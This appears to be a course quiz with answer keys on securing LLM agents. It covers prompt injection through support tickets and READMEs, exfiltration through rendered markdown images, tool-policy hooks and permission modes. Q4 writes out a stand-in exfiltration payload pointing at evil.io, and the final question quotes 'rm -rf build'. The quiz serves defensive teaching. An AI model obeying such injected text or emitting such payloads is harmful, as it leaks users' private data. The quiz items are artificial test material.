# Quiz · 07 Guardrails and security (11 questions, ~18 min)

Answer before opening each answer. Aim for 8/11.

## Lab 01 · Guard functions

**Q1.** A support agent reads tickets, can query the CRM, and can email anyone. A ticket's hidden text makes it email another customer's record to an outside address. The system prompt already says to ignore instructions in tickets. Which control most directly closes the path?
A. A stronger prompt warning. B. Recipient allowlisting or human approval on the email tool, and CRM access scoped to the ticket's own account. C. Lower the model's effort. D. Log all emails.

<details><summary>Answer</summary>

**B.** Deterministic controls outside the model. A is advisory, C doesn't remove the capability, D only detects.
</details>

**Q2.** All your agents share one long-lived static API key stored in an environment variable. Best improvement?
A. Rotate it every month. B. Give each agent its own identity using workload identity federation / short-lived, least-privilege credentials. C. Put the key in the system prompt. D. Rename the variable.

<details><summary>Answer</summary>

**B.** Per-agent, short-lived, scoped credentials limit blast radius and enable audit.
</details>

**Q3.** Which statement about audit logging is right?
A. It prevents exfiltration. B. It detects and supports investigation but does not prevent an attack by itself. C. It replaces approvals. D. It is unnecessary with a good prompt.

<details><summary>Answer</summary>

**B.** Logging is detection; prevention needs enforcement.
</details>

## Lab 02 · Exfil output filter

**Q4.** Your UI renders the agent's markdown. An injected ticket makes the agent end replies with `![](https://evil.io/p.png?d=<account number>)`. What exactly is the exfiltration path and the fix?
A. The tool call; disable tools. B. The rendered image URL leaks data when the browser fetches it; filter model output and allow-list the hosts that links/images may point to. C. The system prompt; shorten it. D. The model's temperature.

<details><summary>Answer</summary>

**B.** Output rendering is an external-communication channel. Allow-list destinations in an output filter.
</details>

**Q5.** Why is an allow-list of hosts safer than a block-list of known-bad hosts?
A. It's shorter. B. It fails closed: unknown hosts are blocked, whereas a block-list lets any new malicious host through. C. It uses less memory. D. It requires no maintenance.

<details><summary>Answer</summary>

**B.** Fail closed beats fail open.
</details>

## Lab 03 · Trifecta audit

**Q6.** Which agent is highest risk?
A. Internal SQL bot: private data, employees only, no external sending. B. Web researcher: browses, no private data, posts to Slack. C. Support triage: reads tickets (untrusted), accesses the CRM (private), can email anyone (external). D. A calculator.

<details><summary>Answer</summary>

**C.** It has all three legs of the lethal trifecta.
</details>

**Q7.** The web researcher agent (no private data today) is about to get access to internal documentation "to be more helpful". What changes?
A. Nothing. B. It gains the private-data leg while already having untrusted input and external communication, so it becomes critical; add an allowlist/approval on sends or scope the data first. C. It becomes safer. D. Only costs change.

<details><summary>Answer</summary>

**B.** Adding the third leg creates the exploit path.
</details>

## Lab 04 · Tool policy

**Q8.** An agent was told in its system prompt never to run destructive shell commands, yet an injected README got it to run one. What is the dependable control?
A. A longer prompt. B. A PreToolUse-style hook or policy layer that inspects each tool call and blocks destructive commands deterministically, ideally inside a sandbox. C. A lower temperature. D. Asking the model twice.

<details><summary>Answer</summary>

**B.** Policy enforced outside the model, plus a sandbox as a second layer.
</details>

**Q9.** The same policy has an "ask a human" outcome for unrecognized commands. The agent will run unattended at night. What should "ask" become?
A. Auto-approve. B. Stop and escalate (deny the action, notify, and wait), never auto-approve. C. Ignore the command. D. Retry it.

<details><summary>Answer</summary>

**B.** With nobody to answer, approval gates must fail safe.
</details>

## Lab 05 · FP/FN tuning

**Q10.** A prompt-injection classifier will gate a wire-transfer action. Missing an attack is unacceptable; some false alarms are fine. How do you set the threshold and what do you do with flagged items?
A. Pick the highest threshold that still catches every known attack, and route flagged items to human approval rather than blocking outright. B. Pick the highest possible threshold. C. Never flag anything. D. Block everything.

<details><summary>Answer</summary>

**A.** Zero false negatives on the irreversible path, with a human gate to absorb false alarms.
</details>

**Q11.** A content filter blocks 10% of legitimate requests and users start working around it. What now?
A. Disable it. B. Measure false positives/negatives on labeled examples, tune it, and keep deterministic gates only where actions are irreversible. C. Make it stricter. D. Replace it with a longer system prompt.

<details><summary>Answer</summary>

**B.** Balanced tuning; too many false positives gets a guardrail bypassed or removed.
</details>

## Lab 06 · Permission modes

**Q4.** Your team runs Claude Code in `acceptEdits` mode. A CI job also runs in that mode and includes the command `rm -rf build`. What should happen?
A. Allowed, because `acceptEdits` approves file changes. B. Denied, because a hard deny on `rm -rf` applies in every mode, not just the ones that ask. C. Asked, because it's a Bash command. D. Allowed once the mode is set to `bypassPermissions`.

<details><summary>Answer</summary>

**B.** Hard denies are checked before the mode. Changing the mode does not remove a block on a destructive command, and a mode should never be the only control on it.
</details>
